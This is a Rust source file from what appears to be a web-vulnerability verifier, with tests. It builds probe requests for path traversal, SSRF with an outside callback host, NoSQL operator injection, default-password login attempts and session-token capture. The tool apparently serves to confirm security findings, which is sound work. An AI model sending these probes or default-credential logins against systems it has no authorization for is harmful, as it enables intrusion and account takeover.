/// host is not the app's own: `//evil.example/x`, `/\evil.example`, `https://evil.example`,
/// `https:/\evil.example`. A relative path stays on the app (None). Follows the URL Standard's
/// parsing for special schemes: tabs and newlines are dropped, `\` counts as `/`, any number of
/// slashes may follow the scheme, and user information before `@` is not the host.
pub(crate) fn redirect_host(location: &str) -> Option<String> {
    let cleaned: String = location
        .trim_matches(|c: char| c <= ' ')
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    let scheme_end = cleaned.find(':').filter(|&end| {
        let scheme = &cleaned[..end];
        scheme.starts_with(|c: char| c.is_ascii_alphabetic())
            && scheme
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'))
    });
    let authority_and_rest = match scheme_end {
        Some(end) => {
            let scheme = cleaned[..end].to_ascii_lowercase();
            if scheme != "http" && scheme != "https" {
                return None;
            }
            let rest = &cleaned[end + 1..];
            // `http:path` on an `http` page is a relative path; with slashes, or on another scheme,
            // the authority follows.
            if scheme == "http" && !rest.starts_with(['/', '\\']) {
                return None;
            }
            rest.trim_start_matches(['/', '\\'])
        }
        None => {
            let rest = cleaned.as_str();
            let mut chars = rest.chars();
            let first = chars.next();
            let second = chars.next();
            if !(matches!(first, Some('/' | '\\')) && matches!(second, Some('/' | '\\'))) {
                return None;
            }
            rest.trim_start_matches(['/', '\\'])
        }
    };
    let authority = authority_and_rest
        .split(['/', '\\', '?', '#'])
        .next()
        .unwrap_or_default();
    let host_port = authority.rsplit('@').next().unwrap_or_default();
    let host = if let Some(inner) = host_port.strip_prefix('[') {
        inner.split(']').next().unwrap_or_default()
    } else {
        host_port.split(':').next().unwrap_or_default()
    };
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    (!host.is_empty()).then_some(host)
}

/// Whether an HTTP response carries the planted file contents. Most handlers return the canary as
/// plain text, but JavaScript code sometimes spreads a string or Buffer into JSON and produces
/// `{"0":"a","1":"b"}` or `{ "type": "Buffer", "data": [97, 98] }`. Those forms are
/// still a content disclosure: reconstruct their ordered values before falling back to the
/// file-found/not-found oracle.
pub(crate) fn response_contains_canary(response: &str, token: &str) -> bool {
    if response.contains(token) {
        return true;
    }
    serde_json::from_str::<serde_json::Value>(response)
        .ok()
        .is_some_and(|value| json_value_contains_reconstructed_text(&value, token))
}

fn json_value_contains_reconstructed_text(value: &serde_json::Value, token: &str) -> bool {
    if indexed_json_text(value).is_some_and(|text| text.contains(token)) {
        return true;
    }
    match value {
        serde_json::Value::Array(values) => values
            .iter()
            .any(|value| json_value_contains_reconstructed_text(value, token)),
        serde_json::Value::Object(values) => values
            .values()
            .any(|value| json_value_contains_reconstructed_text(value, token)),
        _ => false,
    }
}

fn indexed_json_text(value: &serde_json::Value) -> Option<String> {
    let ordered = match value {
        serde_json::Value::Array(values) => values.iter().collect::<Vec<_>>(),
        serde_json::Value::Object(values) => {
            if let Some(data) = values.get("data")
                && values.get("type").and_then(serde_json::Value::as_str) == Some("Buffer")
            {
                return indexed_json_text(data);
            }
            let mut indexed = values
                .iter()
                .map(|(key, value)| key.parse::<usize>().ok().map(|index| (index, value)))
                .collect::<Option<Vec<_>>>()?;
            indexed.sort_unstable_by_key(|(index, _)| *index);
            if indexed
                .iter()
                .enumerate()
                .any(|(expected, (actual, _))| expected != *actual)
            {
                return None;
            }
            indexed.into_iter().map(|(_, value)| value).collect()
        }
        _ => return None,
    };
    let mut bytes = Vec::with_capacity(ordered.len());
    for value in ordered {
        match value {
            serde_json::Value::Number(number) => {
                bytes.push(u8::try_from(number.as_u64()?).ok()?);
            }
            serde_json::Value::String(text) if text.is_ascii() => {
                bytes.extend_from_slice(text.as_bytes());
            }
            _ => return None,
        }
    }
    String::from_utf8(bytes).ok()
}

/// The route with its first `{param}` slot carrying `token` (so a handler that forwards the
/// request path onward carries the token to the marker) and any other slot filled with a
/// placeholder. A route with no slot is returned unchanged — the token cannot ride a fixed path,
/// and that attempt simply will not reproduce. `token` is alphanumeric with `-`, safe in a path
/// segment unencoded.
fn route_with_token(route: &str, token: &str, fillers: &[(String, String)]) -> String {
    let filled = match (route.find('{'), route.find('}')) {
        (Some(start), Some(_)) => match route[start..].find('}').map(|end| start + end) {
            Some(end) => format!("{}{}{}", &route[..start], token, &route[end + 1..]),
            None => route.to_owned(),
        },
        _ => route.to_owned(),
    };
    fill_remaining(&filled, fillers)
}

/// Fills any remaining `{name}` route slot: with the value a guard enclosing the sink pins the slot
/// to (so a branch- or allow-list-gated segment is accepted), falling back to a harmless placeholder
/// so the path still matches when the slot is unconstrained.
pub(crate) fn fill_remaining(path: &str, fillers: &[(String, String)]) -> String {
    let mut out = String::with_capacity(path.len());
    let mut rest = path;
    while let Some(open) = rest.find('{') {
        out.push_str(&rest[..open]);
        match rest[open..].find('}') {
            Some(close) => {
                let name = &rest[open + 1..open + close];
                match fillers.iter().find(|(slot, _)| slot == name) {
                    Some((_, value)) => out.push_str(&encode_segment(value)),
                    None => out.push('1'),
                }
                rest = &rest[open + close + 1..];
            }
            None => {
                out.push_str(&rest[open..]);
                return out;
            }
        }
    }
    out.push_str(rest);
    out
}

/// Minimal percent-encoding for a query key or value: everything but the unreserved set, and the
/// payload's own `/` and `.` kept readable where they are already safe in a query.
/// The literal, slot-free leading portion of a route path: everything before the first `{param}`
/// slot, with any trailing slash removed. `/css/{wildcard}` -> `/css`; `/{wildcard}` -> ``;
/// `/clients` -> `/clients`. This is the path prefix a request must carry to reach a catch-all
/// handler whose tainted input is the request URL/path, so a climbing payload placed beneath it
/// still routes to the handler.
fn route_literal_prefix(path: &str) -> &str {
    let literal = match path.find('{') {
        Some(at) => &path[..at],
        None => path,
    };
    literal.trim_end_matches('/')
}

fn pair(name: &str, value: &str) -> String {
    format!("{}={}", encode(name), encode(value))
}

/// The parameters of a query that carry `value` in the field `name` (see [`nested`]).
pub(super) fn in_query(name: &str, value: &str) -> String {
    let fields = nested::parameters(name, value.into()).into_iter();
    let pairs: Vec<String> = fields.map(|(name, value)| pair(&name, &value)).collect();
    pairs.join("&")
}

/// The parameters of a query that carry the MongoDB `operator` in the field `name`.
fn operator_in_query(name: &str, operator: &str, value: serde_json::Value) -> String {
    if !name.starts_with('/') {
        let (list, text) = match &value {
            serde_json::Value::Array(items) => ("[]", items.first()),
            text => ("", Some(text)),
        };
        let text = text.and_then(serde_json::Value::as_str).unwrap_or_default();
        return format!("{}[{operator}]{list}={}", encode(name), encode(text));
    }
    let fields = nested::parameters(name, serde_json::json!({ operator: value }));
    let pairs: Vec<String> = fields.iter().map(|(name, text)| pair(name, text)).collect();
    pairs.join("&")
}

pub(super) fn encode(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for byte in text.bytes() {
        match byte {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                out.push(byte as char);
            }
            other => out.push_str(&format!("%{other:02X}")),
        }
    }
    out
}

impl Attempt {
    /// The probe's route with the `{name}` slot filled by an already-encoded `encoded` value and
    /// any other slot given a placeholder, as [`place`] does.
    fn target_with(
        &self,
        name: &str,
        route: &str,
        encoded: &str,
        fillers: &[(String, String)],
    ) -> String {
        fill_remaining(&route.replace(&format!("{{{name}}}"), encoded), fillers)
    }
}

/// Encoding for a value that must stay one path segment: everything but RFC 3986 unreserved
/// characters is percent-encoded, `/` included.
fn encode_segment(text: &str) -> String {
    let mut out = String::with_capacity(text.len() * 3);
    for byte in text.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'.' | b'_' | b'~') {
            out.push(byte as char);
        } else {
            out.push_str(&format!("%{byte:02X}"));
        }
    }
    out
}

/// Encoding for a value placed in a path segment: keep `/` and `.` so traversal reaches the
/// sink, encode the rest of what a URL forbids.
fn encode_path(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for byte in text.bytes() {
        match byte {
            b' ' => out.push_str("%20"),
            b'#' | b'?' | b'%' => out.push_str(&format!("%{byte:02X}")),
            other => out.push(other as char),
        }
    }
    out
}

/// The probe's sibling request headers (mined from the handler source) as `(name, value)` pairs,
/// excluding the tainted header itself, each CR/LF-stripped. Sent alongside the tainted header so a
/// handler that forwards or checks another header reaches the sink instead of erroring first.
fn sibling_headers(probe: &Probe, tainted: &str) -> Vec<(String, String)> {
    probe
        .siblings
        .iter()
        .filter(|(key, _)| key != tainted)
        .map(|(key, val)| (key.clone(), header_safe(val)))
        .collect()
}

/// Strips CR/LF from a header value (no request splitting); the payload itself carries no
/// newline for a header entry.
fn header_safe(text: &str) -> String {
    text.chars().filter(|c| *c != '\r' && *c != '\n').collect()
}

fn json_string(value: &str) -> String {
    format!("\"{}\"", json_escape(value))
}

/// A JSON object of the field under test plus any sibling body fields (skipping any that would
/// duplicate the field under test).
fn json_object_fields(field: &str, value: &str, siblings: &[(String, String)]) -> String {
    json_object_holding(field, &json_string(value), siblings)
}

/// [`json_object_fields`] for a field whose value is the JSON `value`.
fn json_object_holding(field: &str, value: &str, siblings: &[(String, String)]) -> String {
    let mut out = format!("{{\"{}\":{value}", json_escape(field));
    for (key, val) in siblings.iter().filter(|(key, _)| key != field) {
        out.push_str(&format!(
            ",\"{}\":{}",
            json_escape(key),
            json_member_value(val)
        ));
    }
    out.push('}');
    nested::in_place(out)
}

/// A JSON body whose array `field` holds one element object carrying `value` under `sink_key`, plus
/// the element-level guard `required` properties, and the top-level sibling fields the handler needs
/// (`{"tasks":[{"downloadUrl":"<value>","action":"video"}],"sessionid":"jsspector"}`).
fn json_array_element_body(
    field: &str,
    sink_key: &str,
    value: &str,
    required: &[(String, String)],
    siblings: &[(String, String)],
) -> String {
    let mut element = format!("{{\"{}\":\"{}\"", json_escape(sink_key), json_escape(value));
    for (key, val) in required {
        if key == sink_key {
            continue;
        }
        element.push_str(&format!(
            ",\"{}\":{}",
            json_escape(key),
            json_member_value(val)
        ));
    }
    element.push('}');
    let mut out = format!("{{\"{}\":[{element}]", json_escape(field));
    for (key, val) in siblings.iter().filter(|(key, _)| *key != field) {
        out.push_str(&format!(
            ",\"{}\":{}",
            json_escape(key),
            json_member_value(val)
        ));
    }
    out.push('}');
    nested::in_place(out)
}

/// Marks a sibling whose value is JSON as it stands: `true` and not the text `"true"`, the text `"1"`
/// and not the number.
const JSON_MEMBER: char = '\u{2}';

/// The sibling value for a field whose text the handler reads with `JSON.parse`: an empty object,
/// which stays text in a JSON body too. The space sets it apart from a filler that is an object.
pub(super) const OBJECT_TEXT: &str = "{ }";

/// The sibling value for a field whose validator asked for a boolean and refused text.
pub(super) fn boolean_member(flag: bool) -> String {
    json_member(&serde_json::Value::Bool(flag))
}

/// The sibling value for a field whose type is known, sent as exactly that.
pub(super) fn json_member(value: &serde_json::Value) -> String {
    format!("{JSON_MEMBER}{value}")
}

/// The value of a sibling that is marked as one of a known type.
pub(super) fn typed_member(value: &str) -> Option<serde_json::Value> {
    serde_json::from_str(value.trim().strip_prefix(JSON_MEMBER)?).ok()
}

/// The words of a sibling, for a form or a query, which have no types.
pub(super) fn member_words(value: &str) -> String {
    match typed_member(value) {
        Some(serde_json::Value::String(text)) => text,
        Some(other) => other.to_string(),
        None => value.to_owned(),
    }
}

/// The value of a sibling, as the request carries it.
pub(super) fn sibling_value(value: &str) -> serde_json::Value {
    serde_json::from_str(&json_member_value(value)).unwrap_or_else(|_| value.into())
}

/// A sibling value serialized as a JSON member value: a JSON literal (an array, object, or number, as
/// a validator-mined `isArray`/`isInt` filler produces) is emitted verbatim, so an array filler stays
/// an array; `true`/`false` and any other value is emitted as a quoted string.
///
/// A bare `true`/`false` would otherwise serialize as a JSON boolean, which breaks a handler that
/// compares the field against the *string* literal `"true"`/`"false"` (`req.body.makenew == "true"`):
/// `true == "true"` is `false` in JavaScript, so the branch that provisions the resource the sink
/// needs is never taken. The string form still satisfies the validators that motivated the verbatim
/// path — express-validator's `isBoolean` and Joi's `boolean()` both accept `"true"`/`"false"` — so
/// quoting a boolean sibling is strictly safer. Numbers stay verbatim (`x == "1"` is already true for
/// the numeric `1`, and a numeric filler keeps NoSQL numeric-field matching intact).
fn json_member_value(value: &str) -> String {
    let trimmed = value.trim();
    if let Some(json) = trimmed.strip_prefix(JSON_MEMBER) {
        return json.to_owned();
    }
    let is_literal = matches!(trimmed, "null")
        || (trimmed != OBJECT_TEXT
            && (trimmed.starts_with('[') || trimmed.starts_with('{'))
            && serde_json::from_str::<serde_json::Value>(trimmed).is_ok())
        || serde_json::from_str::<serde_json::Value>(trimmed)
            .map(|v| v.is_number())
            .unwrap_or(false);
    if is_literal {
        trimmed.to_owned()
    } else {
        format!("\"{}\"", json_escape(value))
    }
}

fn json_object_with_field(field: &str, value: &str, other: &str, other_value: &str) -> String {
    format!(
        "{{\"{}\":\"{}\",\"{}\":\"{}\"}}",
        json_escape(field),
        json_escape(value),
        json_escape(other),
        json_escape(other_value)
    )
}

/// A POST request carrying generated credentials as JSON, for a login or registration endpoint the
/// auth bootstrap exercises. The common credential field names (`email`/`username`, `password`, and
/// a `passwordRepeat` confirmation some registration forms require) are all sent; an endpoint that
/// reads only a subset ignores the rest. The signal is irrelevant — the caller reads the response
/// body for a token rather than matching a marker.
pub fn credential_post(path: &str, email: &str, password: &str) -> Attempt {
    let body = format!(
        "{{\"email\":\"{e}\",\"username\":\"{e}\",\"password\":\"{p}\",\"passwordRepeat\":\"{p}\"}}",
        e = json_escape(email),
        p = json_escape(password),
    );
    Attempt {
        verb: "POST",
        target: path.to_owned(),
        body: Some(body),
        headers: vec![("Content-Type".to_owned(), "application/json".to_owned())],
        signal: Signal::InResponse,
    }
}

/// [`credential_post`] for a registration endpoint that also requires the account `fields` mined
/// from the app (see [`super::plan::registration_fields`]): each password/confirmation field carries
/// the password, an email field the email, and a name-like field the account name. Fields the
/// generic body already sends are left as they are.
pub fn registration_post(path: &str, email: &str, password: &str, fields: &[String]) -> Attempt {
    use super::plan::{CredentialField, credential_field};
    let mut attempt = credential_post(path, email, password);
    let Some(body) = attempt.body.as_mut() else {
        return attempt;
    };
    let Ok(serde_json::Value::Object(mut object)) = serde_json::from_str::<serde_json::Value>(body)
    else {
        return attempt;
    };
    for field in fields {
        let value = match credential_field(field) {
            Some(CredentialField::Password) => password,
            Some(CredentialField::Email | CredentialField::Name) => email,
            None => continue,
        };
        object
            .entry(field.clone())
            .or_insert_with(|| serde_json::Value::String(value.to_owned()));
    }
    *body = serde_json::Value::Object(object).to_string();
    attempt
}

/// The JWT (or other compact `header.payload.signature` bearer token) a login response returns, so
/// the bootstrap can carry it back to the gated request. Scans for the first three-part base64url
/// token: a JWT always begins with a `eyJ` (`{"` base64url) header segment, which anchors the match
/// and avoids mistaking an unrelated dotted string for a token. `None` when the response carries no
/// such token (a failed login, or a scheme the verifier cannot drive).
pub fn extract_bearer_token(body: &str) -> Option<String> {
    let bytes = body.as_bytes();
    let is_tok = |b: u8| b.is_ascii_alphanumeric() || b == b'-' || b == b'_';
    let mut i = 0;
    while let Some(off) = body[i..].find("eyJ") {
        let start = i + off;
        // Not preceded by a token byte, so `eyJ` begins a fresh segment.
        if bytes
            .get(start.wrapping_sub(1))
            .is_none_or(|byte| !is_tok(*byte))
        {
            let mut end = start;
            let mut dots = 0;
            while let Some(byte) = bytes.get(end)
                && (is_tok(*byte) || *byte == b'.')
            {
                if *byte == b'.' {
                    dots += 1;
                }
                end += 1;
            }
            if dots >= 2 {
                let tok = &body[start..end];
                // A well-formed compact token has non-empty segments; guard against a trailing dot.
                if tok.split('.').all(|seg| !seg.is_empty()) {
                    return Some(tok.to_owned());
                }
            }
        }
        i = start + 3;
    }
    None
}

/// `attempt` with a session credential attached: its `cookies` (the minted token under the name the
/// handler reads, `<name>=<token>`, and what the login set) and, for handlers that read the token from the standard bearer header
/// instead, an `Authorization: Bearer` header. Both are additive and harmless to an endpoint that
/// ignores one; together they satisfy the in-handler session lookup however it reads the credential.
pub fn with_session(attempt: &Attempt, cookies: &str, token: &str, others: &[String]) -> Attempt {
    let mut headers = attempt.headers.clone();
    headers.retain(|(k, _)| {
        !k.eq_ignore_ascii_case("cookie") && !k.eq_ignore_ascii_case("authorization")
    });
    if !cookies.is_empty() {
        headers.push(("Cookie".to_owned(), cookies.to_owned()));
    }
    headers.push(("Authorization".to_owned(), format!("Bearer {token}")));
    for name in others {
        if !headers
            .iter()
            .any(|(sent, _)| sent.eq_ignore_ascii_case(name))
        {
            headers.push((name.clone(), token.to_owned()));
        }
    }
    Attempt {
        headers,
        ..attempt.clone()
    }
}

/// `attempt` carrying a session cookie minted through the app's own login (`Cookie: name=value`).
/// Unlike [`with_session`] this attaches no bearer header: the credential is the exact cookie the
/// login's `Set-Cookie` returned, which the framework middleware reads back to authorize the request.
pub fn with_cookie(attempt: &Attempt, cookie_pair: &str) -> Attempt {
    let mut headers = attempt.headers.clone();
    headers.retain(|(k, _)| !k.eq_ignore_ascii_case("cookie"));
    headers.push(("Cookie".to_owned(), cookie_pair.to_owned()));
    Attempt {
        headers,
        ..attempt.clone()
    }
}

/// The cookies to carry from a login response's `Set-Cookie` headers, as a browser sends them back
/// (`name=value; name=value`), or `None` when none looks like a live session. An app may look at more
/// than one: that of the session, and that of its CSRF check. One whose name is session vocabulary
/// (`auth`, `token`, `session`, `sid`, `jwt`) stands first. A cookie being cleared (`Max-Age=0` or a
/// 1970 expiry) or with an empty value carries nothing, and a CSRF token alone is no session.
pub fn session_cookie_pair(set_cookies: &[String]) -> Option<String> {
    let mut alive: Vec<(&str, &str)> = Vec::new();
    for header in set_cookies {
        let pair = header.split(';').next().unwrap_or("").trim();
        let Some((name, value)) = pair.split_once('=') else {
            continue;
        };
        let (name, value) = (name.trim(), value.trim());
        // The last one of a name is the one that a browser keeps.
        alive.retain(|(known, _)| *known != name);
        let lower = header.to_ascii_lowercase();
        let cleared = value.is_empty()
            || lower.contains("max-age=0")
            || lower.contains("expires=thu, 01 jan 1970")
            || lower.contains("expires=thu, 01-jan-1970");
        if !name.is_empty() && !cleared {
            alive.push((name, value));
        }
    }
    let rank = |name: &str| {
        let lower = name.to_ascii_lowercase();
        let session_like = ["auth", "token", "session", "sid", "jwt"]
            .iter()
            .any(|needle| lower.contains(needle));
        match (super::reach::names_a_form_token(name), session_like) {
            (true, _) => 2,
            (false, true) => 0,
            (false, false) => 1,
        }
    };
    if alive.iter().all(|(name, _)| rank(name) == 2) {
        return None;
    }
    alive.sort_by_key(|(name, _)| rank(name));
    let pairs: Vec<String> = alive
        .iter()
        .map(|(name, value)| format!("{name}={value}"))
        .collect();
    Some(pairs.join("; "))
}

/// First-run default credentials to try against a login route for a framework-gated sink, in order.
/// These are published vendor/first-boot defaults an operator is expected to change — the generic
/// equivalent of the payload wordlists elsewhere in this module, not an app-specific secret. The
/// empty password covers apps whose unset-password first boot accepts any/empty input.
pub fn default_login_passwords() -> &'static [&'static str] {
    &["123456", "admin", "password", "changeme", "admin123", ""]
}

/// A login POST carrying a default first-run credential as the common field shapes a login handler
/// reads (`password`, and `email`/`username` for handlers that require an identifier too). Reuses
/// [`credential_post`]'s superset body so one request satisfies either shape.
pub fn default_login_post(path: &str, password: &str) -> Attempt {
    credential_post(path, "admin@local", password)
}

/// A form-urlencoded twin of a JSON-body `attempt`, or `None` when the attempt carries no flat JSON
/// object body. Some Express apps mount `express.urlencoded` before a route but the JSON body parser
/// only after it (so the route reads `req.body` from a form submission, never from JSON); sending the
/// same fields as `application/x-www-form-urlencoded` reaches the handler in that layout. A nested
/// object is written as the extended parser reads it (`options[dir]=x`); a body that is no object has
/// no urlencoded form and is skipped.
pub fn urlencoded_twin(attempt: &Attempt) -> Option<Attempt> {
    let body = attempt.body.as_deref()?;
    let value: serde_json::Value = serde_json::from_str(body).ok()?;
    value.as_object()?;
    let mut fields = Vec::new();
    nested::flatten(&value, String::new(), &mut fields);
    let pairs: Vec<String> = fields.iter().map(|(name, text)| pair(name, text)).collect();
    let mut headers: Vec<(String, String)> = attempt
        .headers
        .iter()
        .filter(|(k, _)| !k.eq_ignore_ascii_case("content-type"))
        .cloned()
        .collect();
    headers.push((
        "Content-Type".to_owned(),
        "application/x-www-form-urlencoded".to_owned(),
    ));
    Some(Attempt {
        verb: attempt.verb,
        target: attempt.target.clone(),
        body: Some(pairs.join("&")),
        headers,
        signal: attempt.signal.clone(),
    })
}

/// Packs `value` into the handler's base64-encoded JSON envelope: a JSON object with `value` under
/// the payload-bearing member and a harmless placeholder under every other member the handler reads
/// (so an early presence guard passes), base64-encoded in the alphabet the handler decodes.
fn envelope_encode(env: &Envelope, value: &str) -> String {
    let mut obj = format!(
        "{{\"{}\":\"{}\"",
        json_escape(&env.field),
        json_escape(value)
    );
    for member in &env.siblings {
        obj.push_str(&format!(
            ",\"{}\":\"{}\"",
            json_escape(member),
            ENVELOPE_PLACEHOLDER
        ));
    }
    obj.push('}');
    base64(obj.as_bytes(), env.url_safe)
}

/// Packs `value` into the structured document the handler's parse function will accept: a JSON object
/// with `value` under the sink-reaching key and a harmless placeholder under every other member the
/// handler reads (so a presence/validity guard passes), wrapped in the literal scaffold the extraction
/// regexes require (frontmatter delimiters, a `metadata:` label).
fn doc_encode(doc: &DocEnvelope, value: &str) -> String {
    let mut obj = format!(
        "{{\"{}\":\"{}\"",
        json_escape(&doc.sink_key),
        json_escape(value)
    );
    for key in &doc.filler_keys {
        obj.push_str(&format!(
            ",\"{}\":\"{}\"",
            json_escape(key),
            ENVELOPE_PLACEHOLDER
        ));
    }
    obj.push('}');
    format!("{}{}{}", doc.prefix, obj, doc.suffix)
}

/// Base64-encodes bytes, in the URL-safe alphabet (`-_`, no padding) when `url_safe`, otherwise
/// standard (`+/`, padded). Node's `Buffer.from` decodes either form, so the encoder matches the
/// handler's declared encoding exactly.
fn base64(input: &[u8], url_safe: bool) -> String {
    let table: &[u8; 64] = if url_safe {
        b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
    } else {
        b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    };
    let encoded = |n: u32, shift: u32| {
        table
            .get(((n >> shift) & 63) as usize)
            .copied()
            .map(char::from)
            .unwrap_or('=')
    };
    let mut out = String::with_capacity(input.len().div_ceil(3) * 4);
    for chunk in input.chunks(3) {
        let b0 = u32::from(chunk.first().copied().unwrap_or_default());
        let b1 = u32::from(chunk.get(1).copied().unwrap_or_default());
        let b2 = u32::from(chunk.get(2).copied().unwrap_or_default());
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(encoded(n, 18));
        out.push(encoded(n, 12));
        if chunk.len() > 1 {
            out.push(encoded(n, 6));
        } else if !url_safe {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(encoded(n, 0));
        } else if !url_safe {
            out.push('=');
        }
    }
    out
}

fn json_escape(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            other => out.push(other),
        }
    }
    out
}

#[cfg(test)]
pub(super) mod tests {
    use super::super::plan::{
        AppendedParam, Entry, Method, MultipartForm, Probe, SqlColumn, SqlDelete, SqlPlan,
    };
    use super::*;

    /// Every argument of a tool call has exactly the type that the tool's schema asks for: a yes is
    /// no text, a text that looks like a number stays one, and a list holds the payload inside.
    #[test]
    fn a_tool_call_has_the_types_of_its_schema() {
        use super::super::mcp::{McpHints, McpTool, candidates};
        let tool = McpTool {
            name: "edit".to_owned(),
            schema: serde_json::json!({"type":"object","required":["paths","force","level","tags"],"properties":{
                "paths":{"type":"array","items":{"type":"string"}},
                "force":{"type":"boolean"},"level":{"enum":["1","2"]},
                "tags":{"type":"array","items":{"type":"string"}}}}),
        };
        let mut probe = Probe::call(
            Method::Mcp,
            "edit".to_owned(),
            Entry::Body(Some("paths".to_owned())),
            VulnClass::PathTraversal,
        );
        probe.mcp = Some(McpHints::default());
        let call = candidates(&probe, &[tool]).unwrap().remove(0);
        let attempt = place(&call, "MCP", "../\"x\"", Signal::InResponse);
        let sent: serde_json::Value = serde_json::from_str(&attempt.body.unwrap()).unwrap();
        assert_eq!(
            sent,
            serde_json::json!({"paths":["../\"x\""],"force":true,"level":"1","tags":["jsspector"]})
        );
    }

    #[test]
    fn learned_profiles_rank_only_the_matching_proof_family() {
        let host = "public.callback.satori.ci".to_owned();
        let canary = Canary::new("token".to_owned())
            .with_marker_host(Some(MARKER_HOST.to_owned()))
            .with_callback_host(Some(host.clone()));
        let probe = probe(VulnClass::Ssrf, "/proxy", Entry::Query("url".to_owned()));
        let (native, native_reordered) = attempts_preferred_with_effect(&probe, &canary, 1, None);
        assert!(!native_reordered);
        assert_eq!(
            attempt_profile(&probe, &native[0], &canary),
            Some("ssrf-direct")
        );
        let (_, direct_reordered) =
            attempts_preferred_with_effect(&probe, &canary, 1, Some("ssrf-direct"));
        assert!(!direct_reordered, "the native first choice is not learned");

        let (preferred, reordered) =
            attempts_preferred_with_effect(&probe, &canary, 1, Some("ssrf-public"));
        assert!(reordered);
        assert_eq!(
            attempt_profile(&probe, &preferred[0], &canary),
            Some("ssrf-public")
        );
        assert!(
            preferred[0].target.contains(&host)
                || preferred[0]
                    .body
                    .as_deref()
                    .is_some_and(|body| body.contains(&host))
        );
    }

    #[test]
    fn a_benign_ssrf_control_preserves_the_verified_request_shape() {
        let token = "18edc1095fe9434801816c-1";
        let verified = Attempt {
            verb: "GET",
            target: format!("/api/read?mode=full&url=http%3A%2F%2Fjss-marker%2F{token}"),
            body: None,
            headers: Vec::new(),
            signal: Signal::ServiceReached(token.to_owned()),
        };

        let benign =
            benign_from_verified_ssrf(&verified, "http://public.callback.satori.ci/control-token")
                .expect("the callback-bearing query value is replaceable");

        assert_eq!(benign.verb, "GET");
        assert_eq!(
            benign.target,
            "/api/read?mode=full&url=http%3A%2F%2Fpublic.callback.satori.ci%2Fcontrol-token"
        );
        assert_eq!(benign.signal, Signal::InResponse);
    }

    #[test]
    fn a_request_without_the_value_keeps_everything_else() {
        let mut probe = probe(
            VulnClass::PathTraversal,
            "/{lang}/page",
            Entry::Query("a b".to_owned()),
        );
        probe.path_fillers = vec![("lang".to_owned(), "en".to_owned())];
        let without = |probe: &Probe| without_value(probe).unwrap();
        assert_eq!(without(&probe).target, "/en/page");
        probe.siblings = vec![
            ("kind".to_owned(), "x y".to_owned()),
            ("a".to_owned(), "b".to_owned()),
        ];
        assert_eq!(without(&probe).target, "/en/page?kind=x%20y&a=b");
        assert_eq!(without(&probe).body, None);

        probe.entry = Entry::Header("x-file".to_owned());
        let headers = benign_with_value(&probe, "a.txt").headers;
        assert_eq!(without(&probe).headers, headers[1..]);
        assert_eq!(without(&probe).target, "/en/page");

        probe.entry = Entry::Body(Some("file".to_owned()));
        probe.method = Method::Post;
        let bare = without(&probe);
        assert_eq!(bare.body.as_deref(), Some(r#"{"kind":"x y","a":"b"}"#));
        assert_eq!(bare.headers, benign_with_value(&probe, "a.txt").headers);
        assert_eq!(bare.verb, "POST");

        // The path itself: the page where it starts.
        probe.entry = Entry::Url;
        for (route, page) in [("/", "/"), ("/{*}", "/"), ("/docs/{*}", "/docs/")] {
            probe.path = route.to_owned();
            assert_eq!(without(&probe).target, page, "{route}");
        }
        for always in [Entry::PathParam("lang".to_owned()), Entry::Body(None)] {
            probe.entry = always;
            assert_eq!(without_value(&probe), None);
        }
    }

    #[test]
    fn a_replay_can_carry_a_fresh_marker_token_everywhere_the_winner_carried_its_own() {
        let token = "18eea79857b5405701c5382-1";
        let verified = Attempt {
            verb: "POST",
            target: format!("/api/websites?probe=http%3A%2F%2Fjss-marker%2F{token}"),
            body: Some(format!("{{\"url\":\"http://jss-marker/{token}\"}}")),
            headers: vec![("X-Ref".to_owned(), format!("http://jss-marker/{token}"))],
            signal: Signal::ServiceReached(token.to_owned()),
        };
        let fresh = with_fresh_service_token(&verified, "18eea79857b5405701c5382x7z").unwrap();
        for text in [
            &fresh.target,
            fresh.body.as_ref().unwrap(),
            &fresh.headers[0].1,
        ] {
            assert!(text.contains("18eea79857b5405701c5382x7z"), "{text}");
            assert!(!text.contains(token), "{text}");
        }
        assert_eq!(
            fresh.signal,
            Signal::ServiceReached("18eea79857b5405701c5382x7z".to_owned())
        );
        let mut unrelated = verified.clone();
        unrelated.target = "/x".to_owned();
        unrelated.body = None;
        unrelated.headers.clear();
        assert!(with_fresh_service_token(&unrelated, "t").is_none());
    }

    #[test]
    fn a_path_borne_ssrf_gets_an_ordinary_path_as_its_fixed_upstream_control() {
        let token = "18eea79857b5405701c5382-1";
        let verified = |target: String| Attempt {
            verb: "GET",
            target,
            body: None,
            headers: vec![("Accept".to_owned(), "*/*".to_owned())],
            signal: Signal::ServiceReached(token.to_owned()),
        };
        // A protocol-relative path that replaced the hard-coded upstream host.
        let benign = fixed_upstream_benign_from_verified_ssrf(
            &verified(format!("//jss-marker/{token}?alt=json")),
            "jsspector-benign",
        )
        .unwrap();
        assert_eq!(benign.target, "/jsspector-benign?alt=json");
        assert_eq!(
            benign.headers,
            vec![("Accept".to_owned(), "*/*".to_owned())]
        );
        assert_eq!(benign.signal, Signal::InResponse);
        // An absolute-form request-target sent to a load balancer.
        let benign = fixed_upstream_benign_from_verified_ssrf(
            &verified(format!("http://jss-marker/{token}")),
            "/jsspector-benign",
        )
        .unwrap();
        assert_eq!(benign.target, "/jsspector-benign");
        // A URL carried in a parameter has a harmless URL to substitute instead.
        let parameter = verified(format!("/api/read?url=http%3A%2F%2Fjss-marker%2F{token}"));
        assert!(fixed_upstream_benign_from_verified_ssrf(&parameter, "x").is_none());
